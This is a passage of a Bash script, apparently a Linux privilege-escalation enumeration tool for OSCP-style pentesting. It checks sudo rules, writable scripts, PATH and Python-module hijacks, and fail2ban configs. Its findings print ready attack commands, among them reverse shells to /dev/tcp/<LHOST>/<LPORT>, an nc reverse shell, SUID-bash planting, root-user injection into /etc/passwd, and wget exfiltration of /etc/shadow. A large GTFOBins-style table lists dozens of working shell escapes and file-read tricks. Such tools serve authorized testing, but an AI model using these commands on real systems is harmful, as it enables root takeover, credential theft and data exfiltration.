                    "Detection: sudo -l + test -w '$script_target' | Runs as root and is writable by $CURRENT_USER — overwrite its contents." \
                    "# OPERATOR CMD (reference only — never executed):\n# printf '#!/bin/bash\\nchmod u+s /bin/bash\\n' > $script_target\n# or: printf '#!/bin/bash\\nbash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\\n' > $script_target\n# sudo $seg"
                IFS=','; continue   # already game-over for this target
            fi

            # ---------- CHECK 1b: writable dir containing the target (CRITICAL 94)
            if [ -n "$script_target" ]; then
                local tdir
                tdir="$(dirname -- "$script_target" 2>/dev/null)"
                if [ -n "$tdir" ] && [ -d "$tdir" ] && [ -w "$tdir" ]; then
                    add_finding "P3B" "SUDO_SCRIPT_DIR_WRITABLE" 94 \
                        "NOPASSWD target dir is WRITABLE: $tdir (contains $script_target)" \
                        "Detection: sudo -l + test -w '$tdir' | Can delete + replace the script even if the file itself is not writable." \
                        "# rm -f $script_target\n# printf '#!/bin/bash\\nbash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\\n' > $script_target\n# chmod +x $script_target\n# sudo $seg"
                fi
            fi

            # Content checks need a readable, regular, non-binary-interpreter file.
            [ -n "$script_target" ] || { IFS=','; continue; }
            [ -f "$script_target" ] && [ -r "$script_target" ] || { IFS=','; continue; }

            local content
            content="$(_hpe_timeout 5 cat -- "$script_target" 2>/dev/null)"
            [ -z "$content" ] && { IFS=','; continue; }

            # If no interpreter was inferred from the sudo command, infer from shebang.
            if [ -z "$interp" ]; then
                local shebang
                shebang="$(printf '%s\n' "$content" | head -n1)"
                case "$shebang" in
                    '#!'*python*) interp="python" ;;
                    '#!'*perl*)   interp="perl"   ;;
                    '#!'*ruby*)   interp="ruby"   ;;
                    '#!'*node*)   interp="node"   ;;
                    '#!'*php*)    interp="php"     ;;
                esac
            fi

            # ---------- CHECK 2: bare/relative command names (CRITICAL 93) ----------
            local cmd_candidates="gzip tar rsync wget curl cp mv rm cat echo python python3 perl ruby node php zip unzip 7z 7za apt yum pip pip3 make gcc cc chmod chown chgrp mkdir mount umount kill service systemctl initdb pg_dump mysqldump mongodump redis-cli git svn ssh scp nc ncat socat find awk sed grep tee date logger openssl"
            local c bare_cmds=""
            for c in $cmd_candidates; do
                _hpe_uses_bare_cmd "$content" "$c" && bare_cmds="$bare_cmds $c"
            done
            bare_cmds="$(printf '%s' "$bare_cmds" | sed -E 's/^[[:space:]]+//')"

            if [ -n "$bare_cmds" ]; then
                local wpd
                wpd="$(_hpe_first_writable_path_dir)"
                if [ -n "$wpd" ]; then
                    local first_bare="${bare_cmds%% *}"
                    add_finding "P3B" "SUDO_SCRIPT_PATH_HIJACK" 93 \
                        "NOPASSWD script uses bare commands + writable PATH dir: $script_target" \
                        "Detection: bare (non-absolute) commands in '$script_target' + writable PATH dir '$wpd' | Bare commands: $bare_cmds" \
                        "# OPERATOR CMD (reference only):\n# printf '#!/bin/bash\\nbash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\\n' > $wpd/$first_bare\n# chmod +x $wpd/$first_bare\n# sudo $seg"
                else
                    track_gap "P3B: $script_target uses bare commands ($bare_cmds) but no writable PATH dir found"
                fi
            fi

            # ---------- CHECK 3: writable interpreter modules (CRITICAL 92) ----------
            if [ "$interp" = "python" ]; then
                local imports
                imports="$(grep -oE '^[[:space:]]*(import|from)[[:space:]]+[a-zA-Z_][a-zA-Z0-9_]*' "$script_target" 2>/dev/null \
                    | awk '{print $NF}' | sort -u)"
                if [ -n "$imports" ]; then
                    local pypath
                    pypath="$(_hpe_timeout 5 python3 -I -c 'import sys
print("\n".join(p for p in sys.path if p))' 2>/dev/null)"
                    [ -z "$pypath" ] && pypath="$(_hpe_timeout 5 python -I -c 'import sys
print("\n".join([p for p in sys.path if p]))' 2>/dev/null)"
                    # Always consider the script's own directory (sys.path[0]).
                    local script_dir
                    script_dir="$(dirname -- "$script_target" 2>/dev/null)"

                    local imp
                    for imp in $imports; do
                        local hit=0 pdir
                        while IFS= read -r pdir; do
                            [ -z "$pdir" ] && continue
                            if [ -f "$pdir/${imp}.py" ] && [ -w "$pdir/${imp}.py" ]; then
                                add_finding "P3B" "SUDO_PYTHON_MODULE_HIJACK" 92 \
                                    "NOPASSWD Python script imports a WRITABLE module: $pdir/${imp}.py" \
                                    "Detection: 'import $imp' in '$script_target' + test -w '$pdir/${imp}.py'" \
                                    "# OPERATOR CMD (reference only):\n# printf 'import os\\nos.system(\"chmod u+s /bin/bash\")\\n' >> $pdir/${imp}.py\n# sudo $seg"
                                hit=1; break
                            fi
                            if [ ! -e "$pdir/${imp}.py" ] && [ -d "$pdir" ] && [ -w "$pdir" ]; then
                                add_finding "P3B" "SUDO_PYTHON_PATH_PLANT" 88 \
                                    "Can plant Python module '$imp' in writable sys.path dir: $pdir" \
                                    "Detection: 'import $imp' in '$script_target' + writable sys.path dir '$pdir' (module not yet present there)" \
                                    "# printf 'import os\\nos.system(\"/bin/bash -p\")\\n' > $pdir/${imp}.py\n# sudo $seg"
                                hit=1; break
                            fi
                        done <<MODEOF
$script_dir
$pypath
MODEOF
                        [ "$hit" -eq 1 ] && continue
                    done
                fi
            fi

            # ---------- CHECK 4: unsafe deserialization / exec patterns (HIGH 85) ----------
            local dangerous=""
            case "$interp" in
                python)
                    dangerous="$(grep -nE 'yaml\.load[[:space:]]*\((^|[^,]*$)|pickle\.load|cPickle\.load|eval[[:space:]]*\(|exec[[:space:]]*\(|os\.system[[:space:]]*\(|os\.popen|subprocess\.[A-Za-z_]+\([^)]*shell[[:space:]]*=[[:space:]]*True|__import__[[:space:]]*\(|[^.]\binput[[:space:]]*\(' "$script_target" 2>/dev/null | head -5)" ;;
                ruby)
                    dangerous="$(grep -nE 'YAML\.load[[:space:]]*\(|Marshal\.load|eval[[:space:]]*\(|%x\{|`|system[[:space:]]*\(|exec[[:space:]]*\(|Open3\.' "$script_target" 2>/dev/null | head -5)" ;;
                php)
                    dangerous="$(grep -nE 'unserialize[[:space:]]*\(|eval[[:space:]]*\(|assert[[:space:]]*\(|system[[:space:]]*\(|exec[[:space:]]*\(|passthru[[:space:]]*\(|shell_exec[[:space:]]*\(|popen[[:space:]]*\(|proc_open[[:space:]]*\(' "$script_target" 2>/dev/null | head -5)" ;;
                perl)
                    dangerous="$(grep -nE '\beval[[:space:]]*[({]|\bsystem[[:space:]]*\(|\bexec[[:space:]]*\(|\bqx[({/]|\`|open[[:space:]]*\([^)]*\|' "$script_target" 2>/dev/null | head -5)" ;;
                node)
                    dangerous="$(grep -nE '\beval[[:space:]]*\(|child_process|exec[[:space:]]*\(|execSync|vm\.runIn|Function[[:space:]]*\(' "$script_target" 2>/dev/null | head -5)" ;;
                *)  # shell script
                    dangerous="$(grep -nE '(^|[[:space:]])eval[[:space:]]|(^|[[:space:]])(source|\.)[[:space:]]+[^[:space:]]|(^|[[:space:]])exec[[:space:]]|xargs[^|]*(sh|bash)|(bash|sh)[[:space:]]+-c|\beval[[:space:]]+"?\$' "$script_target" 2>/dev/null | head -5)" ;;
            esac
            if [ -n "$dangerous" ]; then
                add_finding "P3B" "SUDO_SCRIPT_DANGEROUS_PATTERN" 85 \
                    "NOPASSWD script contains dangerous patterns: $script_target" \
                    "Detection: grep dangerous calls in '$script_target' | Lines:\n$dangerous" \
                    "# Review the script for injection points reachable via arguments / env / referenced files:\n# grep -nE 'eval|exec|system|yaml.load|pickle|unserialize|Marshal.load' $script_target"
            fi

            # ---------- CHECK 5: writable config/data files referenced (HIGH 82) ----------
            local referenced_files rf
            referenced_files="$(grep -oE '/[A-Za-z0-9/_.-]+\.(conf|cfg|ini|sh|bash|txt|json|yaml|yml|xml|env|db|sqlite|sqlite3|list|dat|csv|properties)' "$script_target" 2>/dev/null \
                | sort -u | head -20)"
            if [ -n "$referenced_files" ]; then
                while IFS= read -r rf; do
                    [ -z "$rf" ] && continue
                    [ "$rf" = "$script_target" ] && continue
                    if [ -f "$rf" ] && [ -w "$rf" ]; then
                        add_finding "P3B" "SUDO_SCRIPT_WRITABLE_CONFIG" 82 \
                            "NOPASSWD script references a WRITABLE file: $rf (in $script_target)" \
                            "Detection: file path '$rf' referenced by '$script_target' + test -w '$rf' | If sourced/parsed as root, inject commands or malicious data." \
                            "# If '$rf' is sourced: echo 'chmod u+s /bin/bash' >> $rf ; sudo $seg\n# If parsed as data: craft a payload row that the script passes to a shell/eval"
                    fi
                done <<REFEOF
$referenced_files
REFEOF
            fi

            # ---------- CHECK 6: git ext:: transport injection (HIGH 78) ----------
            if grep -qE '(^|[^[:alnum:]_./-])git([[:space:]]).*(clone|pull|fetch|remote|submodule|ls-remote)' "$script_target" 2>/dev/null \
               || grep -qE '/git([[:space:]]).*(clone|pull|fetch|remote|submodule|ls-remote)' "$script_target" 2>/dev/null; then
                add_finding "P3B" "SUDO_SCRIPT_GIT_INJECTION" 78 \
                    "NOPASSWD script runs git clone/pull/fetch: $script_target" \
                    "Detection: git transport command in '$script_target' | If any URL/remote is user-controllable, ext:: transport yields code exec (CVE-2022-24439)." \
                    "# If you control the URL/remote the script uses:\n# git clone 'ext::sh -c \"chmod u+s /bin/bash >&2\"' /tmp/x\n# (recursive submodules also fetch attacker-controlled .gitmodules URLs)"
            fi

            IFS=','
        done
        IFS="$IFS_SAVE"
    done <<SUDOEOF
$sudo_out
SUDOEOF

    # ===== CHECK 7: wildcard arguments in NOPASSWD rules (HIGH 80) ============
    while IFS= read -r line; do
        printf '%s\n' "$line" | grep -Eq 'NOPASSWD:.*\*' || continue
        local rule_cmd
        rule_cmd="$(printf '%s\n' "$line" | sed -E 's/.*NOPASSWD:[[:space:]]*//')"
        add_finding "P3B" "SUDO_WILDCARD_RULE" 80 \
            "NOPASSWD rule contains a wildcard: $rule_cmd" \
            "Detection: sudo -l | A '*' in the rule lets you pass arbitrary arguments, which often enables argument/option injection." \
            "# Inspect the binary's argument handling for injection:\n# tar  --checkpoint=1 --checkpoint-action=exec=sh\n# rsync -e 'sh -c reverse' / 7za/7z @listfile / wget --use-askpass / cmd followed by ';' or shell metachars"
    done <<SUDOWEOF
$sudo_out
SUDOWEOF

    # ===== CHECK 8: fail2ban / iptables restart + writable config chain ======
    if printf '%s\n' "$sudo_out" | grep -qiE 'fail2ban|iptables'; then
        local f2b_writable="" f
        while IFS= read -r f; do
            [ -z "$f" ] && continue
            [ -f "$f" ] && [ -w "$f" ] && { f2b_writable="$f"; break; }
        done < <(_hpe_timeout 10 find /etc/fail2ban/ -type f \( -name '*.conf' -o -name '*.local' \) 2>/dev/null)
        if [ -n "$f2b_writable" ]; then
            add_finding "P3B" "SUDO_FAIL2BAN_CHAIN" 90 \
                "sudo fail2ban/iptables control + WRITABLE fail2ban config: $f2b_writable" \
                "Detection: sudo -l mentions fail2ban/iptables + writable config '$f2b_writable' | Rewrite an action to run as root, then trigger/reload." \
                "# Edit actionban in $f2b_writable to: /bin/bash -c 'chmod u+s /bin/bash'\n# sudo fail2ban-client reload   (or restart)\n# Trigger a ban (e.g. several failed SSH logins) to fire actionban"
        else
            track_gap "P3B: sudo allows fail2ban/iptables control but no writable fail2ban config found"
        fi
    fi

    # Restore globbing if we disabled it.
    [ "$_hpe_glob_was_on" -eq 1 ] && set +f
    IFS="$IFS_SAVE"
    return 0
}


# ==============================================================================
# BANNER
# ==============================================================================
show_banner() {
    printf '%s%s' "$CYN" "$BLD"
    cat << 'BANNEREOF'
  _   _             _     ____       _       _____
 | | | |_   _ _ __ | |_  |  _ \ _ __(_)_   _| ____|___  ___
 | |_| | | | | '_ \| __| | |_) | '__| \ \ / /  _| / __|/ __|
 |  _  | |_| | | | | |_  |  __/| |  | |\ V /| |___\__ \ (__
 |_| |_|\__,_|_| |_|\__| |_|   |_|  |_| \_/ |_____|___/\___|
BANNEREOF
    printf '%s' "$RST"
    printf '%s        Hunt-PrivEsc v%s — Linux PrivEsc Enumeration%s\n' "$BLD" "$HP_VERSION" "$RST"
    printf '        OSCP Compliant — READ-ONLY — No exploitation\n'
    printf '        Budget: %ss | LHOST: %s | LPORT: %s | Target: %s\n' \
        "$TOTAL_BUDGET" "${LHOST:-<unset>}" "$LPORT" "$TARGET_IP"
    [ "$EXAM_MODE" -eq 1 ] && printf '        %s%s[EXAM MODE]%s CRITICAL + HIGH findings only\n' "$RED" "$BLD" "$RST"
    printf '\n'
}
banner() { show_banner; }

# ==============================================================================
# GTFOBINS DATABASE (v1.1 — 120+ entries, 5-field format)
# Record: bin|method|class|description|command
#   class: shell=privshell, write=file overwrite, read=file read, exfil=network, unusual=flag
# ==============================================================================
gtfobins_lookup() {
    local bin="$1" method="${2:-suid}"
    case "$method" in
        suid)
            case "$bin" in
                bash)        echo "bash|suid|shell|SUID bash keeps privileges with -p|bash -p" ;;
                dash)        echo "dash|suid|shell|SUID dash keeps privileges with -p|dash -p" ;;
                ash)         echo "ash|suid|shell|SUID ash keeps privileges with -p|ash -p" ;;
                busybox)     echo "busybox|suid|shell|SUID busybox spawns a -p shell|busybox sh -p" ;;
                csh)         echo "csh|suid|shell|SUID csh keeps privileges with -b|csh -b" ;;
                tcsh)        echo "tcsh|suid|shell|SUID tcsh keeps privileges with -b|tcsh -b" ;;
                ksh)         echo "ksh|suid|shell|SUID ksh keeps privileges with -p|ksh -p" ;;
                zsh)         echo "zsh|suid|shell|SUID zsh keeps privileges with -p|zsh -p" ;;
                env)         echo "env|suid|shell|SUID env launches a -p shell|env /bin/sh -p" ;;
                find)        echo "find|suid|shell|SUID find spawns a privileged shell|find . -exec /bin/sh -p \\; -quit" ;;
                nmap)        echo "nmap|suid|shell|Old nmap interactive mode shell|nmap --interactive  then  !sh" ;;
                python)      echo "python|suid|shell|SUID python execs a -p shell|python -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'" ;;
                python3)     echo "python3|suid|shell|SUID python3 execs a -p shell|python3 -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'" ;;
                perl)        echo "perl|suid|shell|SUID perl execs /bin/sh|perl -e 'exec \"/bin/sh\";'" ;;
                ruby)        echo "ruby|suid|shell|SUID ruby execs /bin/sh|ruby -e 'exec \"/bin/sh\"'" ;;
                php)         echo "php|suid|shell|SUID php exec with -p|php -r \"pcntl_exec('/bin/sh', ['-p']);\"" ;;
                node)        echo "node|suid|shell|SUID node spawns a -p shell|node -e 'require(\"child_process\").spawn(\"/bin/sh\", [\"-p\"], {stdio: [0, 1, 2]});'" ;;
                awk|gawk|mawk|nawk) echo "$bin|suid|shell|SUID awk runs system()|$bin 'BEGIN {system(\"/bin/sh -p\")}'" ;;
                lua)         echo "lua|suid|shell|SUID lua os.execute -p shell|lua -e 'os.execute(\"/bin/sh -p\")'" ;;
                vim|vi)      echo "$bin|suid|shell|SUID vim shell escape|$bin -c ':!/bin/sh'" ;;
                less)        echo "less|suid|shell|SUID less pager shell escape|less /etc/passwd  then  !/bin/sh" ;;
                more)        echo "more|suid|shell|SUID more pager shell escape|more /etc/passwd  then  !/bin/sh" ;;
                socat)       echo "socat|suid|shell|SUID socat spawns interactive shell|socat stdin exec:/bin/sh,pty,stderr,setsid,sigint,sane" ;;
                nc|ncat|netcat) echo "$bin|suid|shell|SUID netcat reverse shell|$bin -e /bin/sh <LHOST> <LPORT>" ;;
                cp)          echo "cp|suid|write|SUID cp can overwrite /etc/passwd|cp (overwrite /etc/passwd with crafted root entry)" ;;
                mv)          echo "mv|suid|write|SUID mv can replace /etc/shadow|mv (replace /etc/shadow with crafted file)" ;;
                ar)          echo "ar|suid|write|SUID ar writes archive member to any path|ar r /etc/shadow /dev/stdin" ;;
                cat)         echo "cat|suid|read|SUID cat reads any file|cat /etc/shadow" ;;
                dd)          echo "dd|suid|read|SUID dd reads any file|dd if=/etc/shadow" ;;
                diff)        echo "diff|suid|read|SUID diff leaks file contents|diff --line-format=%L /dev/null /etc/shadow" ;;
                head)        echo "head|suid|read|SUID head reads any file|head -c 1073741824 /etc/shadow" ;;
                tail)        echo "tail|suid|read|SUID tail reads any file|tail -c 1073741824 /etc/shadow" ;;
                od)          echo "od|suid|read|SUID od dumps any file|od -An -c /etc/shadow" ;;
                xxd)         echo "xxd|suid|read|SUID xxd reads any file|xxd /etc/shadow | xxd -r" ;;
                sort)        echo "sort|suid|read|SUID sort reads any file|sort /etc/shadow" ;;
                strings)     echo "strings|suid|read|SUID strings reads any file|strings /etc/shadow" ;;
                base64)      echo "base64|suid|read|SUID base64 reads any file|base64 /etc/shadow | base64 -d" ;;
                base32)      echo "base32|suid|read|SUID base32 reads any file|base32 /etc/shadow | base32 -d" ;;
                openssl)     echo "openssl|suid|read|SUID openssl reads any file|openssl enc -in /etc/shadow" ;;
                wget)        echo "wget|suid|exfil|SUID wget exfiltrates file to operator|wget --post-file=/etc/shadow http://<LHOST>:<LPORT>/" ;;
                file)        echo "file|suid|unusual|SUID file — unusual, inspect manually|file /etc/shadow" ;;
                start-stop-daemon) echo "start-stop-daemon|suid|shell|SUID start-stop-daemon spawns a -p shell|start-stop-daemon -n \$RANDOM -S -x /bin/sh -- -p" ;;
                *)           return 1 ;;
            esac ;;
        sudo)
            case "$bin" in
                bash)        echo "bash|sudo|shell|sudo bash root shell|sudo bash" ;;
                dash)        echo "dash|sudo|shell|sudo dash root shell|sudo dash" ;;
                doas)        echo "doas|sudo|shell|sudo doas root shell|doas /bin/sh" ;;
                find)        echo "find|sudo|shell|sudo find root shell|sudo find . -exec /bin/sh \\; -quit" ;;
                python)      echo "python|sudo|shell|sudo python shell|sudo python -c 'import os; os.system(\"/bin/sh\")'" ;;
                python3)     echo "python3|sudo|shell|sudo python3 shell|sudo python3 -c 'import os; os.system(\"/bin/sh\")'" ;;
                perl)        echo "perl|sudo|shell|sudo perl shell|sudo perl -e 'exec \"/bin/sh\";'" ;;
                ruby)        echo "ruby|sudo|shell|sudo ruby shell|sudo ruby -e 'exec \"/bin/sh\"'" ;;
                php)         echo "php|sudo|shell|sudo php shell|sudo php -r \"pcntl_exec('/bin/sh');\"" ;;
                node)        echo "node|sudo|shell|sudo node shell|sudo node -e 'require(\"child_process\").spawn(\"/bin/sh\", {stdio: [0, 1, 2]});'" ;;
                env)         echo "env|sudo|shell|sudo env shell|sudo env /bin/sh" ;;
                awk|gawk)    echo "$bin|sudo|shell|sudo awk shell|sudo $bin 'BEGIN {system(\"/bin/sh\")}'" ;;
                mawk)        echo "mawk|sudo|shell|sudo mawk shell|sudo mawk 'BEGIN {system(\"/bin/sh\")}'" ;;
                lua)         echo "lua|sudo|shell|sudo lua shell|sudo lua -e 'os.execute(\"/bin/sh\")'" ;;
                vim|vi)      echo "$bin|sudo|shell|sudo vim shell escape|sudo $bin -c ':!/bin/sh'" ;;
                less)        echo "less|sudo|shell|sudo less pager escape|sudo less /etc/profile  then  !/bin/sh" ;;
                more)        echo "more|sudo|shell|sudo more pager escape|sudo more /etc/profile  then  !/bin/sh" ;;
                nmap)        echo "nmap|sudo|shell|sudo nmap interactive shell|sudo nmap --interactive  then  !sh" ;;
                tar)         echo "tar|sudo|shell|sudo tar checkpoint shell|sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh" ;;
                zip)         echo "zip|sudo|shell|sudo zip test-command shell|sudo zip /tmp/x.zip /etc/hosts -T -TT 'sh #'" ;;
                rsync)       echo "rsync|sudo|shell|sudo rsync -e shell|sudo rsync -e 'sh -c \"sh 0<&2 1>&2\"' 127.0.0.1:/dev/null" ;;
                wget)        echo "wget|sudo|shell|sudo wget use-askpass shell|TF=\$(mktemp); chmod +x \$TF; echo -e '#!/bin/sh\\n/bin/sh' > \$TF; sudo wget --use-askpass=\$TF 0" ;;
                curl)        echo "curl|sudo|read|sudo curl reads arbitrary files|sudo curl file:///etc/shadow" ;;
                apt-get|apt) echo "$bin|sudo|shell|sudo apt pager shell|sudo $bin changelog apt  then  !/bin/sh" ;;
                dpkg)        echo "dpkg|sudo|shell|sudo dpkg pager escape|sudo dpkg -l  then  !/bin/sh" ;;
                rpm)         echo "rpm|sudo|shell|sudo rpm lua eval shell|sudo rpm --eval '%{lua:os.execute(\"/bin/sh\")}'" ;;
                pip|pip3)    echo "$bin|sudo|shell|sudo pip setup.py shell|TF=\$(mktemp -d); echo 'import os; os.execl(\"/bin/sh\", \"sh\")' > \$TF/setup.py; sudo $bin install \$TF" ;;
                docker)      echo "docker|sudo|shell|sudo docker mount host|sudo docker run -v /:/host --rm -it alpine chroot /host sh" ;;
                lxc|lxd)     echo "$bin|sudo|shell|mount host via lxc/lxd|lxc init alpine c -c security.privileged=true; lxc config device add c host disk source=/ path=/mnt/root recursive=true; lxc start c; lxc exec c /bin/sh" ;;
                screen)      echo "screen|sudo|shell|sudo screen root shell|sudo screen" ;;
                tmux)        echo "tmux|sudo|shell|sudo tmux root shell|sudo tmux" ;;
                journalctl)  echo "journalctl|sudo|shell|sudo journalctl pager escape|sudo journalctl  then  !/bin/sh" ;;
                systemctl)   echo "systemctl|sudo|shell|sudo systemctl pager escape|sudo systemctl  then  !sh" ;;
                service)     echo "service|sudo|shell|sudo service path traversal|sudo service ../../bin/sh ." ;;
                mount)       echo "mount|sudo|shell|sudo mount bind shell|sudo mount -o bind /bin/sh /bin/mount; sudo mount" ;;
                strace)      echo "strace|sudo|shell|sudo strace shell|sudo strace -o /dev/null /bin/sh" ;;
                ltrace)      echo "ltrace|sudo|shell|sudo ltrace shell|sudo ltrace -b -L /bin/sh" ;;
                gdb)         echo "gdb|sudo|shell|sudo gdb shell escape|sudo gdb -nx -ex '!sh' -ex quit" ;;
                git)         echo "git|sudo|shell|sudo git pager shell|sudo git -p help config  then  !/bin/sh" ;;
                ed)          echo "ed|sudo|shell|sudo ed shell escape|sudo ed  then  !/bin/sh" ;;
                sed)         echo "sed|sudo|shell|sudo sed e-command shell|sudo sed -n '1e exec sh 1>&0' /etc/hosts" ;;
                tee)         echo "tee|sudo|write|sudo tee appends root user|echo 'user2:\$(openssl passwd -6 password):0:0:root:/root:/bin/bash' | sudo tee -a /etc/passwd" ;;
                man)         echo "man|sudo|shell|sudo man pager escape|sudo man man  then  !/bin/sh" ;;
                ftp)         echo "ftp|sudo|shell|sudo ftp shell escape|sudo ftp  then  !/bin/sh" ;;
                mysql)       echo "mysql|sudo|shell|sudo mysql shell escape|sudo mysql -e '\\! /bin/sh'" ;;
                ssh)         echo "ssh|sudo|shell|sudo ssh ProxyCommand shell|sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x" ;;
                nano)        echo "nano|sudo|shell|sudo nano execute-command shell|sudo nano  then  Ctrl+R Ctrl+X  then  reset; sh 1>&0 2>&0" ;;
                socat)       echo "socat|sudo|shell|sudo socat exec shell|sudo socat stdin exec:/bin/sh" ;;
                yum)         echo "yum|sudo|shell|sudo yum RPM post-install shell|sudo yum localinstall -y x.rpm (crafted RPM with %post /bin/sh)" ;;
                apache2)     echo "apache2|sudo|read|sudo apache2 config error leaks file|sudo apache2 -f /etc/shadow" ;;
                cpulimit)    echo "cpulimit|sudo|shell|sudo cpulimit root child|sudo cpulimit -l 100 -f -- /bin/sh" ;;
                expect)      echo "expect|sudo|shell|sudo expect interactive shell|sudo expect -c 'spawn /bin/sh; interact'" ;;
                flock)       echo "flock|sudo|shell|sudo flock root command|sudo flock -u / /bin/sh" ;;
                ionice)      echo "ionice|sudo|shell|sudo ionice root command|sudo ionice /bin/sh" ;;
                ip)          echo "ip|sudo|shell|sudo ip netns root shell|sudo ip netns add foo; sudo ip netns exec foo /bin/sh" ;;
                nice)        echo "nice|sudo|shell|sudo nice root command|sudo nice /bin/sh" ;;
                nohup)       echo "nohup|sudo|shell|sudo nohup root shell|sudo nohup /bin/sh -c 'sh <\$(tty) >\$(tty) 2>\$(tty)'" ;;
                nsenter)     echo "nsenter|sudo|shell|sudo nsenter PID 1 namespaces = root|sudo nsenter -t 1 -m -u -i -n -p -- /bin/sh" ;;
                pdb)         echo "pdb|sudo|shell|sudo pdb os.system shell|sudo pdb /dev/null  then  import os; os.system(\"/bin/sh\")" ;;
                run-parts)   echo "run-parts|sudo|shell|sudo run-parts matching binary|sudo run-parts --new-session --regex '^sh\$' /bin" ;;
                setarch)     echo "setarch|sudo|shell|sudo setarch root command|sudo setarch \$(arch) /bin/sh" ;;
                start-stop-daemon) echo "start-stop-daemon|sudo|shell|sudo start-stop-daemon root process|sudo start-stop-daemon -n X -S -x /bin/sh" ;;
                taskset)     echo "taskset|sudo|shell|sudo taskset root command|sudo taskset 1 /bin/sh" ;;
                time)        echo "time|sudo|shell|sudo time root command|sudo time /bin/sh" ;;
                timeout)     echo "timeout|sudo|shell|sudo timeout root command|sudo timeout 7d /bin/sh" ;;
                unshare)     echo "unshare|sudo|shell|sudo unshare root shell|sudo unshare /bin/sh" ;;
                watch)       echo "watch|sudo|shell|sudo watch root shell|sudo watch -x sh -c 'reset 1>&2; exec sh 1>&0 2>&0'" ;;
                xargs)       echo "xargs|sudo|shell|sudo xargs root command|sudo xargs -a /dev/null sh" ;;
                xxd)         echo "xxd|sudo|read|sudo xxd reads any file|sudo xxd /etc/shadow | xxd -r" ;;
                base32)      echo "base32|sudo|read|sudo base32 reads any file|sudo base32 /etc/shadow | base32 -d" ;;
                base64)      echo "base64|sudo|read|sudo base64 reads any file|sudo base64 /etc/shadow | base64 -d" ;;
                hping3)      echo "hping3|sudo|shell|sudo hping3 interactive prompt shell escape|sudo hping3  then at the hping3> prompt type:  /bin/sh -p" ;;
                gcore)       echo "gcore|sudo|read|sudo gcore dumps a root process memory for creds|sudo gcore <root_pid>  then  strings core.<pid> | grep -i pass" ;;
                composer)    echo "composer|sudo|shell|sudo composer runs a script from composer.json|echo '{\"scripts\":{\"x\":\"/bin/sh\"}}' > composer.json; sudo composer run-script x" ;;
                facter)      echo "facter|sudo|shell|sudo facter loads a malicious custom Ruby fact|echo 'exec(\"/bin/sh\")' > /tmp/x.rb; sudo facter --custom-dir /tmp/" ;;
                *)           return 1 ;;
            esac ;;
        cap)
            case "$bin" in
                python|python3) echo "$bin|cap|shell|cap_setuid python setuid(0) shell|$bin -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'" ;;
                node)           echo "node|cap|shell|cap_setuid node setuid shell|node -e 'process.setuid(0); require(\"child_process\").spawn(\"/bin/sh\", {stdio: [0, 1, 2]});'" ;;
                perl)           echo "perl|cap|shell|cap_setuid perl setuid shell|perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec \"/bin/sh\";'" ;;
                ruby)           echo "ruby|cap|shell|cap_setuid ruby setuid shell|ruby -e 'Process::Sys.setuid(0); exec \"/bin/sh\"'" ;;
                php)            echo "php|cap|shell|cap_setuid php setuid shell|php -r \"posix_setuid(0); system('/bin/sh');\"" ;;
                gdb)            echo "gdb|cap|shell|cap_setuid gdb setuid shell|gdb -nx -ex 'python import os; os.setuid(0)' -ex '!sh' -ex quit" ;;
                vim|vi)         echo "$bin|cap|shell|cap_setuid vim setuid shell|$bin -c ':py3 import os; os.setuid(0)' -c ':!/bin/sh'" ;;
                *)              return 1 ;;
            esac ;;
        *) return 1 ;;
    esac
}

# ==============================================================================
# P1: SYSTEM INFO + KERNEL
# ==============================================================================
enum_system_info() {
    write_section "P1: SYSTEM INFO + KERNEL"
    check_budget || { write_growl "Budget exceeded — skipping P1"; return 0; }

    write_sniff "cat /etc/os-release /etc/issue"
    local os_name=""
    [ -r /etc/os-release ] && os_name="$(. /etc/os-release 2>/dev/null; echo "${PRETTY_NAME:-$NAME $VERSION}")"
    [ -z "$os_name" ] && [ -r /etc/issue ] && os_name="$(head -n1 /etc/issue 2>/dev/null)"
    write_track "OS: ${os_name:-unknown}"

    write_sniff "uname -a ; uname -r"
    local kver karch kfull knum
    kver="$(uname -r 2>/dev/null)"; karch="$(uname -m 2>/dev/null)"
    kfull="$(uname -a 2>/dev/null)"
    write_track "Kernel: $kver  Arch: $karch  Host: $(hostname 2>/dev/null)"

    knum="$(printf '%s' "$kver" | grep -oE '^[0-9]+\.[0-9]+\.[0-9]+' | head -n1)"
    [ -z "$knum" ] && knum="$(printf '%s' "$kver" | grep -oE '^[0-9]+\.[0-9]+' | head -n1).0"

    if [ -r /proc/sys/kernel/randomize_va_space ]; then
        local aslr; aslr="$(cat /proc/sys/kernel/randomize_va_space 2>/dev/null)"
        [ "$aslr" = "0" ] && write_growl "ASLR DISABLED (0)" || write_track "ASLR: $aslr"
    fi

    local in_container=""
    [ -f /.dockerenv ] && in_container="docker (/.dockerenv)"
    [ -z "$in_container" ] && grep -qiE 'docker|lxc|kubepods|containerd' /proc/1/cgroup 2>/dev/null && \
        in_container="$(grep -oiE 'docker|lxc|kubepods|containerd' /proc/1/cgroup 2>/dev/null | head -n1)"
    [ -n "$in_container" ] && { write_bite "Container detected: $in_container"; add_finding "P1" "CONTAINER" 60 "Running inside: $in_container" "Container escape surface" "# DETECTION: cat /proc/1/cgroup | grep -iE 'docker|lxc|kubepod'\n# [TARGET] ls -la /var/run/docker.sock\n# [TARGET] capsh --print\n# [TARGET] mount | grep /host\n# [TARGET] fdisk -l 2>/dev/null\n#\n# METHOD A -- Docker socket escape:\n#   [TARGET] docker run -v /:/host --rm -it alpine chroot /host sh\n#\n# METHOD B -- Mounted host filesystem:\n#   [TARGET] ls /host/   (if /host is mounted)\n#   [TARGET] chroot /host /bin/bash\n#\n# NEXT STEPS: check capsh --print for dangerous caps (SYS_ADMIN, SYS_PTRACE)"; }

    local virt=""; command -v systemd-detect-virt >/dev/null 2>&1 && virt="$(systemd-detect-virt 2>/dev/null)"
    [ -z "$virt" ] || [ "$virt" = "none" ] && virt="bare-metal/unknown"
    write_track "Virtualization: $virt"

    local sudover=""
